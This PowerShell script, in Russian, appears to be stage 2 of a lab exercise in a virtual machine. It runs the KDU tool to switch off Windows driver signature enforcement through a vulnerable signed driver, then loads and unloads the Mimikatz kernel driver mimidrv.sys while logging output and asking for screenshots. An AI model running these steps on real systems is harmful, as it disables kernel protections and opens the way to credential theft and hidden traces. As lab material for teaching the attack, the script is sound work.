<#
    Этап 2. Обход контроля подписи драйверов утилитой KDU (-dse):
    флаг DSE переводится из 6 в 0 через уязвимый подписанный драйвер.
#>

. (Join-Path $PSScriptRoot 'lib.ps1')

Write-Section 'ЭТАП 2. Обход DSE утилитой KDU'
Assert-Admin

if (Test-HvciRunning) {
    Write-Fail 'VBS/HVCI уже запущены: KDU не сможет изменить флаг DSE.'
    Write-Info 'Выключите VBS (этап 4 этой работы выполняется позже) либо пересоздайте ВМ из исходного образа.'
    throw 'KDU не работает при включённом HVCI'
}

$kdu = Get-KduPath
Write-Info ('KDU: ' + $kdu)

Write-Step 'Изменение флага DSE: kdu -dse'
$out = Invoke-Cap -Title 'kdu -dse' -Exe $kdu -Arguments @('-dse')
Save-Text -Name 'E04_kdu_dse.txt' -Text $out | Out-Null

$wasEnabled = $out -match 'value:\s*6'
$nowZero = $out -match 'new value to be written:\s*0'
if ($nowZero) {
    Write-Ok 'флаг DSE переведён в 0 (было 6) — контроль подписи драйверов отключён до перезагрузки'
} elseif ($out -match 'HVCI') {
    Write-Fail 'KDU прервал работу из-за HVCI — сначала выключите VBS'
} else {
    Write-Warn2 'ожидаемая строка «new value to be written: 0» не найдена — смотрите вывод выше'
}

Wait-Shot 'E04' 'KDU: DSE 6 -> 0' 'окно консоли kdu -dse со строкой DSE flags ... value: 6, new value to be written: 0 и Write result verification succeeded'

Write-Step ('Повторная загрузка драйвера ' + $script:Mkz + ': «!+»')
$out2 = Invoke-Mkz -Commands @('!+')
$loaded = ($out2 -match 'driver loaded') -or ($out2 -match '\+\] .*mimidrv')
if ($loaded) {
    Write-Ok 'драйвер mimidrv.sys загрузился — обход DSE сработал'
} else {
    Write-Warn2 ('признак успешной загрузки не найден: смотрите вывод ' + $script:Mkz)
}
Save-Text -Name 'E05_mkz_after_kdu.txt' -Text $out2 | Out-Null

Wait-Shot 'E05' ('Драйвер ' + $script:MkzDrv + '.sys загружен после обхода DSE') ('окно консоли ' + $script:Mkz + ' с сообщением о загрузке драйвера (без ERROR kldr)')

Write-Step 'Удаление следов установки драйвера: «!-»'
$out3 = Invoke-Mkz -Commands @('!-')
if ($out3 -match 'driver unloaded|unloaded') {
    Write-Ok 'драйвер выгружен, служба удалена'
} else {
    Write-Warn2 ('признак выгрузки не найден: смотрите вывод ' + $script:Mkz)
}
Save-Text -Name 'E06_mkz_unload.txt' -Text $out3 | Out-Null

Wait-Shot 'E06' ('Выгрузка драйвера ' + $script:MkzDrv + '.sys («!-»)') ('окно консоли ' + $script:Mkz + ' с сообщением о выгрузке драйвера')

Pause-Reboot 'вернуть флаг DSE в исходное значение 6 (перезагрузка)'

Complete-Stage -Stage 2
